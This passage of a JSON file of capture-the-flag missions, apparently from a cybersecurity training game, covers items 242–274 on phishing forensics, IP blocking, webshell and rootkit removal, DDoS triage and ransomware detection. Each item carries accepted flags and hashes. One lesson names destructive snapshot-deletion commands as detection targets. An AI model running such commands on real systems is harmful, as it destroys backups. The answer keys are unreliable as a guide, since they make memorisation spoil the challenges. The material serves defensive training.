      "prompt": "[ELITE OSINT] Correlate 3 passive lab artifacts: \"tls-cert lab-vault-01.fs.local\", \"whois-lab 185.220.101.45\", and \"git-log\" — compute the SHA-256 of \"9941:AS205100:7c88d10\" using \"hash 9941:AS205100:7c88d10\" and submit the first 10 hex chars!",
      "answers": [
        "54d9c841d1",
        "54d9c841d1749b8b4f307a0cec22ac1822d9309318f3375d5e23e16eba8e24d4"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Verify CT SAN (9941), ASN (AS205100), commit (7c88d10), then run: hash 9941:AS205100:7c88d10 -> first 10 hex chars!",
      "toolHint": "hash",
      "lesson": "Synthesizing CT logs, ASN/WHOIS, and Git history creates verifiable passive threat-intelligence dossiers."
    },
    {
      "num": 243,
      "id": "CTF-243",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Reversing",
      "domain": "Reversing // Multi-Stage Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE Reversing Boss: Dual-Artifact Key Synthesis",
      "prompt": "[ELITE REVERSING] Combine the serial integer from \"decompile license_check.elf\" (105) with the XOR key byte from \"objdump xor_vault.bin\" (4D): run \"hmac 105-4D rev-master\" and submit the first 10 hex chars!",
      "answers": [
        "92fc46f91c",
        "92fc46f91ccacd254d67f162e5b967e36d1c32e3617f4a6aca8d576831929a95"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Solve license_check.elf (105) & xor_vault.bin (4D), then run: hmac 105-4D rev-master -> first 10 hex chars!",
      "toolHint": "hmac",
      "lesson": "Linking constants extracted across multiple binaries mirrors real multi-module malware family reverse engineering."
    },
    {
      "num": 244,
      "id": "CTF-244",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Pwn",
      "domain": "Pwn // Binary Defense Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE Pwn Defense Boss: Full Stack + Heap Safety Verification",
      "prompt": "[ELITE BINARY DEFENSE] Combine the exact stack offset from \"gdb-lab legacy_auth.elf\" (48) and the wrapped allocation bytes from \"gdb-lab alloc_calc.elf\" (4): run \"hash offset48-wrap4\" and submit the first 10 hex chars!",
      "answers": [
        "3b26ca246d",
        "3b26ca246d80515e5aac5000a1892a7a374839eade3f422c98639ca2bb9b457a"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Inspect gdb-lab legacy_auth.elf (48) & gdb-lab alloc_calc.elf (4), then run: hash offset48-wrap4 -> first 10 hex chars!",
      "toolHint": "gdb-lab",
      "lesson": "Mastering both stack layout bounds and integer wrap-around arithmetic equips engineers to audit C/C++ code safely."
    },
    {
      "num": 245,
      "id": "CTF-245",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Stego",
      "domain": "Stego // Multi-Media Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE Stego Boss: 3-Medium Forensic Synthesis",
      "prompt": "[ELITE STEGO] Unwrap this combined 3-layer stego evidence blob (Base32 -> Base64 -> ROT13): \"KUYFUN2SNNSFGVSFJJTFEMCWK5MDC4CPKJVWIU2SLAYD2===\" offline in TerminalDeck!",
      "answers": [
        "fs{stego_tri_master}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b32dec <blob> -> b64dec <out> -> rot13 <out>  (or open \"codec\" + AUTO-DECODE!)",
      "toolHint": "autodecode",
      "lesson": "Chaining decoders offline cleanly uncovers nested payloads carved from EXIF, PNG trailers, and audio streams."
    },
    {
      "num": 246,
      "id": "CTF-246",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE Mobile & Hardware Boss: Full IoT/Mobile Audit Synthesis",
      "prompt": "[ELITE MOBILE/HW] Combine the router UART baud rate from \"firmware-inspect router_fw_v2.bin\" (115200) and the BLE GATT door service UUID from \"firmware-inspect smartlock_ble.gatt\" (0xFF10): run \"hmac 115200 0xFF10\" and submit the first 10 hex chars!",
      "answers": [
        "da10321cee",
        "da10321ceeabb1b032f78b6f3130357c2f5f3adf1d15ba3d2771830d23fb0a3a"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Check firmware-inspect router_fw_v2.bin (115200) & smartlock_ble.gatt (0xFF10), then run: hmac 115200 0xFF10 -> first 10 hex chars!",
      "toolHint": "firmware-inspect",
      "lesson": "Full-stack IoT audits inspect mobile apps, wireless BLE/Wi-Fi protocols, AND underlying embedded firmware together."
    },
    {
      "num": 247,
      "id": "CTF-247",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Web // Full-Chain Recon Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE Web Boss: Cross-VM Multi-Endpoint Correlation",
      "prompt": "[ELITE WEB] Correlate 3 live sandbox targets: \"curl http://10.10.20.22/swagger.json\" (2022), \"curl http://10.10.35.60/account/settings/avatar.css\" (3560), and \"curl http://10.10.50.90/static/app.bundle.js\" (9042). Run \"hash 2022-3560-9042\" and submit the first 10 hex chars!",
      "answers": [
        "2e2b10a49c",
        "2e2b10a49cc4041c94ef22f7c8aad1a0e156dcfa5539936100da0d5864d0a5e7"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Probe all 3 targets via curl, then run: hash 2022-3560-9042 -> first 10 hex chars!",
      "toolHint": "curl",
      "lesson": "Real enterprise web assessments correlate exposed specs, CDN caching flaws, and frontend secret leaks across microservices."
    },
    {
      "num": 248,
      "id": "CTF-248",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Forensics // Full IR Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE DFIR Boss: Multi-Log Timeline Reconstruction",
      "prompt": "[ELITE FORENSICS] Correlate 3 live workstation artifacts: auth.log brute-force IP (185.220.101.45), rogue beacon PID from \"ps aux\" (4821), and audit.log execve syscall (59). Run \"hmac 185.220.101.45 4821:59\" and submit the first 10 hex chars!",
      "answers": [
        "a6a8fb4067",
        "a6a8fb4067c9e2d376c5f7e7ddea86790a32860972074c7f3adc1202e9f9345f"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Correlate auth.log + ps aux + audit.log, then run: hmac 185.220.101.45 4821:59 -> first 10 hex chars!",
      "toolHint": "grep",
      "lesson": "Correlating network logs, live process trees, and kernel auditd syscalls builds airtight forensic incident timelines."
    },
    {
      "num": 249,
      "id": "CTF-249",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Crypto // 5-Layer Apex Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE Crypto Boss: 5-Stage Offline Cipher Gauntlet",
      "prompt": "[ELITE CRYPTO] Break all 4 stacked layers offline (URL -> Base64 -> Repeating-XOR \"GUARD\" -> Rev): \"%4D%32%45%67%4D%47%51%67%4D%44%51%67%4D%44%49%67%4D%44%55%67%4D%54%67%67%4D%44%63%67%4D%44%51%67%4D%47%49%67%4D%44%55%67%4D%47%49%67%4D%47%45%67%4D%44%51%67%4D%44%51%67%4D%47%51%67%4D%44%45%67%4D%6D%55%67%4D%54%49%67%4D%54%51%3D\"! Chain: urldec -> b64dec -> xor GUARD -> rev!",
      "answers": [
        "fs{five_layer_apex}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: urldec <blob> -> b64dec <out> -> xor GUARD <out> -> rev <out>",
      "toolHint": "autodecode",
      "lesson": "Deobfuscating 4+ stacked encoding & cipher layers offline proves elite cryptanalysis precision."
    },
    {
      "num": 250,
      "id": "CTF-250",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Grandmaster Finale // All 9 Categories",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "GRANDMASTER CAPSTONE (250/250): Unbreakable White-Hat Seal",
      "prompt": "[🏆 FINAL BOSS 250/250] Synthesize your mastery across ALL 9 CTF Categories (Web, Crypto, Forensics, OSINT, Reversing, Pwn Defense, Stego, Misc, Mobile & Hardware)! Unwrap this final 4-layer Sovereign Seal: \"M2MgNjAgNzAgNmEgMWUgMTkgMTMgMWYgMDkgMGEgMGIgMGYgMGMgMGEgMGMgMGMgMWUgMWMgMGQgMGEgMTkgMmIgMGQgMGQ=\" (b64dec -> xor APEX -> rev -> atbash) to unlock FULL UNRESTRICTED WORLD CYBER-INTEL & TIER-1 WALL OF FAME!",
      "answers": [
        "fs{ciso_grandmaster_250}",
        "ciso_grandmaster_250"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b64dec <seal> -> xor APEX <out> -> rev <out> -> atbash <out> -> flag FS{CISO_GRANDMASTER_250}",
      "toolHint": "b64dec",
      "lesson": "CONGRATULATIONS! You mastered all 250 core missions — now advance into Missions 251–300 (Citizen Anti-Scam, National Infrastructure & Sovereign Cyber Defense)!"
    },
    {
      "num": 251,
      "id": "CTF-251",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Anti-Scam & Email DFIR",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Citizen Shield #01: Spoofed Gov Tax Phishing Punycode Audit",
      "prompt": "[ANTI-SCAM LAB] A scam ring emailed citizens claiming a fake tax refund! Run \"mail-inspect phishing_gov.eml\", spot the Punycode lookalike Return-Path (xn--...), and Base64-decode the ?tok= payload via \"b64dec\"!",
      "answers": [
        "fs{phish_punycode_251}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: mail-inspect phishing_gov.eml -> b64dec <tok_value>",
      "toolHint": "mail-inspect",
      "lesson": "Inspecting Return-Path, Authentication-Results (SPF/DKIM/DMARC), and xn-- Punycode domains protects citizens from fake government portals."
    },
    {
      "num": 252,
      "id": "CTF-252",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Anti-Scam & Email DFIR",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Citizen Shield #02: Fake Bank OTP Scam Tracker Extraction",
      "prompt": "[ANTI-SCAM LAB] Run \"mail-inspect scam_bank.eml\" to expose a Reply-To hijack attempting to steal citizens' 6-digit SMS OTPs — decode Embedded-Tracker-Hex via \"hex2txt\"!",
      "answers": [
        "fs{scam_otp_phish_252}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: mail-inspect scam_bank.eml -> hex2txt <hex>",
      "toolHint": "mail-inspect",
      "lesson": "Real banks never demand 6-digit OTP codes via urgent email links; stripping tracker IOCs helps CERT shut down scam relays fast."
    },
    {
      "num": 253,
      "id": "CTF-253",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Anti-Scam & Email DFIR",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Citizen Shield #03: CEO Typosquatting BEC Header Hunt",
      "prompt": "[ANTI-SCAM LAB] Inspect \"mail-inspect bec_wire.eml\" — scammers swapped \"ll\" for \"11\" in the sender domain to trick finance staff! Extract the Audit-IOC FS{...} flag!",
      "answers": [
        "fs{bec_typosquat_253}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: mail-inspect bec_wire.eml and read the Audit-IOC line.",
      "toolHint": "mail-inspect",
      "lesson": "Typosquatted domains (\"payro11\") plus urgency pressure (\"DO NOT CALL\") are textbook Business Email Compromise indicators."
    },
    {
      "num": 254,
      "id": "CTF-254",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Anti-Scam Defense",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Citizen Shield #04: Live Phishing Relay IP Firewall Block",
      "prompt": "[⚡ LIVE ACTION] From \"mail-inspect phishing_gov.eml\", identify the scam relay IP (203.0.113.211) that failed SPF and BLOCK it LIVE on the perimeter gateway via \"ufw deny from 203.0.113.211\"!",
      "answers": [
        "fs{blocked_phish_211}"
      ],
      "actionPatterns": [
        "^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+)203\\.0\\.113\\.211\\b"
      ],
      "actionExample": "ufw deny from 203.0.113.211",
      "hint": "Step 1: mail-inspect phishing_gov.eml  |  Step 2: ufw deny from 203.0.113.211",
      "toolHint": "ufw",
      "lesson": "Blocking verified phishing relay IPs immediately halts bulk scam waves targeting employees and citizens."
    },
    {
      "num": 255,
      "id": "CTF-255",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Anti-Scam Defense",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Citizen Shield #05: Live Scam Domain DNS Sinkhole",
      "prompt": "[⚡ LIVE ACTION] Protect every workstation on the local network from accidentally visiting fake banking/gov scam domains by enabling protective DNS sinkholing LIVE via \"patch dns sinkhole\"!",
      "answers": [
        "fs{patch_dns_sinkhole}"
      ],
      "actionPatterns": [
        "^patch\\s+dns\\s+sinkhole$"
      ],
      "actionExample": "patch dns sinkhole",
      "hint": "Execute live command: patch dns sinkhole",
      "toolHint": "patch",
      "lesson": "Protective DNS sinkholes redirect known scam and malware domains to a safe warning page before any credential is entered."
    },
    {
      "num": 256,
      "id": "CTF-256",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Anti-Scam Defense",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Citizen Shield #06: Live Lookalike & Punycode Mail Filter",
      "prompt": "[⚡ LIVE ACTION] Block incoming typosquatted and xn-- Punycode homograph domains at the mail gateway LIVE via \"patch mail block-lookalike\"!",
      "answers": [
        "fs{patch_mail_lookalike}"
      ],
      "actionPatterns": [
        "^patch\\s+mail\\s+block-lookalike$"
      ],
      "actionExample": "patch mail block-lookalike",
      "hint": "Execute live command: patch mail block-lookalike",
      "toolHint": "patch",
      "lesson": "Quarantining newly registered lookalike and Punycode lookalike domains neutralizes impersonation scams before they reach inboxes."
    },
    {
      "num": 257,
      "id": "CTF-257",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "Anti-Scam & OSINT",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Citizen Shield #07: Scam Infrastructure IOC Extraction",
      "prompt": "[OSINT/DFIR LAB] Run built-in \"iocs Scam alert from 198.51.100.144 via https://fake-aid.invalid contact fraud@scam.invalid CVE-2026-9901\" to test offline IOC extraction — submit the extracted IPv4!",
      "answers": [
        "198.51.100.144"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: iocs Scam alert from 198.51.100.144 ... and read IPv4.",
      "toolHint": "iocs",
      "lesson": "Extracting structured IOCs (IPs, URLs, emails, hashes) lets defenders file clean takedown tickets with registrars and CERTs."
    },
    {
      "num": 258,
      "id": "CTF-258",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Crypto",
      "domain": "Anti-Scam & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Citizen Shield #08: Fake Support Wallet Seed Audit Education",
      "prompt": "[CRYPTO LAB] Scammers lure victims into pasting 12-word recovery phrases on phishing sites! Decode this offline citizen-safety warning (Base64): \"RlN7TkVWRVJfU0hBUkVfU0VFRF8yNTh9\" via \"b64dec\"!",
      "answers": [
        "fs{never_share_seed_258}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: b64dec <string>",
      "toolHint": "b64dec",
      "lesson": "No legitimate developer, bank, or government agency will EVER ask for your 12/24-word seed phrase or OTP code."
    },
    {
      "num": 259,
      "id": "CTF-259",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Forensics",
      "domain": "Anti-Scam Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Citizen Shield #09: Lawful CERT Scam Report Hash Seal",
      "prompt": "[DFIR LAB] Prepare tamper-proof evidence for police/CERT takedown: hash the evidence string \"cert-phish-203.0.113.211\" with \"hash cert-phish-203.0.113.211\" and submit the first 10 hex chars!",
      "answers": [
        "efcf2b174e",
        "efcf2b174ed739a0f583e77217a8ec9e8c1641fda9cfb5fc30ca6b5a421e0431"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hash cert-phish-203.0.113.211 -> first 10 hex chars of SHA-256.",
      "toolHint": "hash",
      "lesson": "Attaching SHA-256 digests and UTC timestamps preserves legal chain-of-custody when reporting cybercrime to authorities."
    },
    {
      "num": 260,
      "id": "CTF-260",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Anti-Scam Defense",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Citizen Shield #10: Live Citizen Browser Phishing Guard",
      "prompt": "[⚡ LIVE ACTION] Enforce strict browser Safe-Browsing & DNS-over-HTTPS anti-scam filtering across managed endpoints LIVE via \"patch browser safe-guard\"!",
      "answers": [
        "fs{patch_browser_guard}"
      ],
      "actionPatterns": [
        "^patch\\s+browser\\s+safe-guard$"
      ],
      "actionExample": "patch browser safe-guard",
      "hint": "Execute live command: patch browser safe-guard",
      "toolHint": "patch",
      "lesson": "Hardened browser policies block malicious redirects, drive-by downloads, and fake login popups for everyday users."
    },
    {
      "num": 261,
      "id": "CTF-261",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Portal Defacement DFIR",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Infra Shield #01: Live Webshell Backdoor Eradication",
      "prompt": "[⚡ LIVE ACTION] A defacement actor planted a hidden webshell at \"/var/www/html/.shell.php\"! Inspect it via \"cat /var/www/html/.shell.php\" then eradicate it LIVE using \"rm /var/www/html/.shell.php\"!",
      "answers": [
        "fs{webshell_eradicated_261}"
      ],
      "actionPatterns": [
        "^rm\\s+(-[rf]+\\s+)?/var/www/html/\\.shell\\.php$"
      ],
      "actionExample": "rm /var/www/html/.shell.php",
      "hint": "Step 1: cat /var/www/html/.shell.php  |  Step 2: rm /var/www/html/.shell.php",
      "toolHint": "rm",
      "lesson": "Finding hidden dotfile webshells (.shell.php) and closing the upload flaw stops repeated public portal defacements."
    },
    {
      "num": 262,
      "id": "CTF-262",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Linux Persistence DFIR",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Infra Shield #02: Live Rogue Systemd Timer Eradication",
      "prompt": "[⚡ LIVE ACTION] Run \"systemctl list-timers\" to spot a rogue persistence timer (\"rogue-sync.timer\") silently replanting malware! Disable it LIVE via \"systemctl disable rogue-sync.timer\"!",
      "answers": [
        "fs{systemd_persist_262}"
      ],
      "actionPatterns": [
        "^systemctl\\s+(disable|stop|mask)(\\s+--now)?\\s+rogue-sync\\.timer$"
      ],
      "actionExample": "systemctl disable rogue-sync.timer",
      "hint": "Step 1: systemctl list-timers  |  Step 2: systemctl disable rogue-sync.timer",
      "toolHint": "systemctl",
      "lesson": "Auditing systemd timers alongside cron jobs is essential on modern Linux servers because attackers hide persistence in /etc/systemd/system."
    },
    {
      "num": 263,
      "id": "CTF-263",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Linux Rootkit Defense",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Infra Shield #03: Live LD_PRELOAD Userland Rootkit Removal",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/ld.so.preload\" via \"cat /etc/ld.so.preload\" — a stealth userland rootkit (.libhide.so) hooks every process! Eradicate it LIVE via \"rm /etc/ld.so.preload\"!",
      "answers": [
        "fs{ld_preload_clean_263}"
      ],
      "actionPatterns": [
        "^rm\\s+(-[rf]+\\s+)?/etc/ld\\.so\\.preload$"
      ],
      "actionExample": "rm /etc/ld.so.preload",
      "hint": "Step 1: cat /etc/ld.so.preload  |  Step 2: rm /etc/ld.so.preload",
      "toolHint": "rm",
      "lesson": "Inspecting /etc/ld.so.preload catches userland rootkits that hide rogue processes and files from standard tools."
    },
    {
      "num": 264,
      "id": "CTF-264",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Linux Privilege Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Infra Shield #04: Live Sudoers NOPASSWD Escalation Lock",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/sudoers.d/ops\" via \"cat /etc/sudoers.d/ops\" — www-data has passwordless sudo on /usr/bin/find (instant root escalation)! Seal sudoers LIVE via \"patch sudoers restrict\"!",
      "answers": [
        "fs{sudoers_nopass_264}",
        "fs{patch_sudoers}"
      ],
      "actionPatterns": [
        "^patch\\s+sudoers\\s+restrict$"
      ],
      "actionExample": "patch sudoers restrict",
      "hint": "Step 1: cat /etc/sudoers.d/ops  |  Step 2: patch sudoers restrict",
      "toolHint": "patch",
      "lesson": "Never grant web service accounts (www-data) NOPASSWD sudo rights on binaries like find, vim, python, or tar."
    },
    {
      "num": 265,
      "id": "CTF-265",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "DDoS & Availability Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Infra Shield #05: Layer-7 HTTP Flood Log Triage",
      "prompt": "[FORENSICS LAB] Inspect \"/var/log/nginx/ddos.log\" via \"cat /var/log/nginx/ddos.log\" — spot the 18,400 req/s flood hitting /login and capture its FS{...} tag!",
      "answers": [
        "fs{ddos_l7_200}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/log/nginx/ddos.log",
      "toolHint": "cat",
      "lesson": "Correlating HTTP 429 spikes and source subnets rapidly separates real Layer-7 DDoS floods from normal traffic surges."
    },
    {
      "num": 266,
      "id": "CTF-266",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "DDoS & Availability Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Infra Shield #06: Live Layer-7 Flood Source Block",
      "prompt": "[⚡ LIVE ACTION] Block the active Layer-7 DDoS source IP discovered in \"/var/log/nginx/ddos.log\" (198.51.100.200) LIVE via \"ufw deny from 198.51.100.200\"!",
      "answers": [
        "fs{blocked_ddos_200}"
      ],
      "actionPatterns": [
        "^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+)198\\.51\\.100\\.200\\b"
      ],
      "actionExample": "ufw deny from 198.51.100.200",
      "hint": "Step 1: cat /var/log/nginx/ddos.log  |  Step 2: ufw deny from 198.51.100.200",
      "toolHint": "ufw",
      "lesson": "Dropping abusive flood sources at the edge firewall protects origin CPU and database connection pools."
    },
    {
      "num": 267,
      "id": "CTF-267",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "DDoS & Availability Defense",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Infra Shield #07: Live Kernel TCP SYN-Cookies Activation",
      "prompt": "[⚡ LIVE ACTION] \"/var/log/nginx/ddos.log\" flagged tcp_syn_backlog at 99% with syncookies OFF! Enable kernel SYN-flood protection LIVE via \"patch ddos syn-cookies\"!",
      "answers": [
        "fs{patch_ddos_syncookies}"
      ],
      "actionPatterns": [
        "^patch\\s+ddos\\s+syn-cookies$"
      ],
      "actionExample": "patch ddos syn-cookies",
      "hint": "Execute live command: patch ddos syn-cookies",
      "toolHint": "patch",
      "lesson": "net.ipv4.tcp_syncookies=1 keeps public servers responsive during heavy TCP SYN floods without exhausting backlog queues."
    },
    {
      "num": 268,
      "id": "CTF-268",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Web Integrity Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Infra Shield #08: Live File Integrity Monitoring (FIM) Lock",
      "prompt": "[⚡ LIVE ACTION] Protect public webroot files against silent defacement by enabling real-time File Integrity Monitoring (Wazuh/AIDE) LIVE via \"patch integrity fim-lock\"!",
      "answers": [
        "fs{patch_fim_lock}"
      ],
      "actionPatterns": [
        "^patch\\s+integrity\\s+fim-lock$"
      ],
      "actionExample": "patch integrity fim-lock",
      "hint": "Execute live command: patch integrity fim-lock",
      "toolHint": "patch",
      "lesson": "Real-time FIM alerts defenders within seconds if any unauthorized file is dropped or altered inside /var/www/html."
    },
    {
      "num": 269,
      "id": "CTF-269",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "OSINT",
      "domain": "DNS & PKI Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Infra Shield #09: Sovereign Portal DNS CAA Certificate Lock",
      "prompt": "[OSINT/DNS LAB] Query \"dig gov-portal.fs.local\" to inspect its CAA (Certification Authority Authorization) record restricting which CA can issue TLS certificates, and submit its FS{...} flag!",
      "answers": [
        "fs{gov_caa_lock_269}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig gov-portal.fs.local and read the CAA record.",
      "toolHint": "dig",
      "lesson": "DNS CAA records stop rogue or compromised certificate authorities from minting unauthorized TLS certs for your domain."
    },
    {
      "num": 270,
      "id": "CTF-270",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "OSINT",
      "domain": "DNS & PKI Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Infra Shield #10: Live DNS CAA Enforcement Patch",
      "prompt": "[⚡ LIVE ACTION] Lock certificate issuance strictly to authorized CAs across all public domains LIVE via \"patch dns caa-lock\"!",
      "answers": [
        "fs{patch_dns_caa}"
      ],
      "actionPatterns": [
        "^patch\\s+dns\\s+caa-lock$"
      ],
      "actionExample": "patch dns caa-lock",
      "hint": "Execute live command: patch dns caa-lock",
      "toolHint": "patch",
      "lesson": "Pairing DNS CAA with Certificate Transparency monitoring catches misissued certificates immediately."
    },
    {
      "num": 271,
      "id": "CTF-271",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "DDoS & Availability Defense",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Infra Shield #11: Live Edge Rate-Limit & Challenge Zone",
      "prompt": "[⚡ LIVE ACTION] Enable adaptive Layer-7 request rate zones on /login and API endpoints LIVE via \"patch ddos rate-zone\"!",
      "answers": [
        "fs{patch_ddos_ratezone}"
      ],
      "actionPatterns": [
        "^patch\\s+ddos\\s+rate-zone$"
      ],
      "actionExample": "patch ddos rate-zone",
      "hint": "Execute live command: patch ddos rate-zone",
      "toolHint": "patch",
      "lesson": "Layered rate limiting absorbs automated floods at the reverse proxy while keeping legitimate citizens online."
    },
    {
      "num": 272,
      "id": "CTF-272",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "Web & Crypto Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Infra Shield #12: Defacement Alert Double-Layer IOC Decode",
      "prompt": "[CRYPTO LAB] Integrity sensor emitted an alert tag wrapped in Base32 -> Hex: \"GQ3DKMZXMI2TANDGGUZDKNBUGE2GGNLGGUZTIMJUGY2DKNLGGMZDGNZTGI3WI===\". Chain \"b32dec\" -> \"hex2txt\" offline!",
      "answers": [
        "fs{portal_safe_272}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b32dec <blob> -> hex2txt <out> (or autodecode <blob>)",
      "toolHint": "autodecode",
      "lesson": "Offline alert decoding keeps emergency incident indicators confidential during active portal defense."
    },
    {
      "num": 273,
      "id": "CTF-273",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Ransomware DFIR",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #01: Pre-Ransomware Snapshot Wiper Detection",
      "prompt": "[FORENSICS LAB] Inspect \"/var/log/ransomware_edr.log\" via \"cat /var/log/ransomware_edr.log\" — spot the T1490 recovery-inhibition attack (\"lvremove -f\") and capture its Ransom_Tag!",
      "answers": [
        "fs{ransom_t1490_stop}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/log/ransomware_edr.log",
      "toolHint": "cat",
      "lesson": "Alerting on MITRE T1490 (vssadmin delete shadows / lvremove / wbadmin) catches ransomware seconds BEFORE mass encryption!"
    },
    {
      "num": 274,
      "id": "CTF-274",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
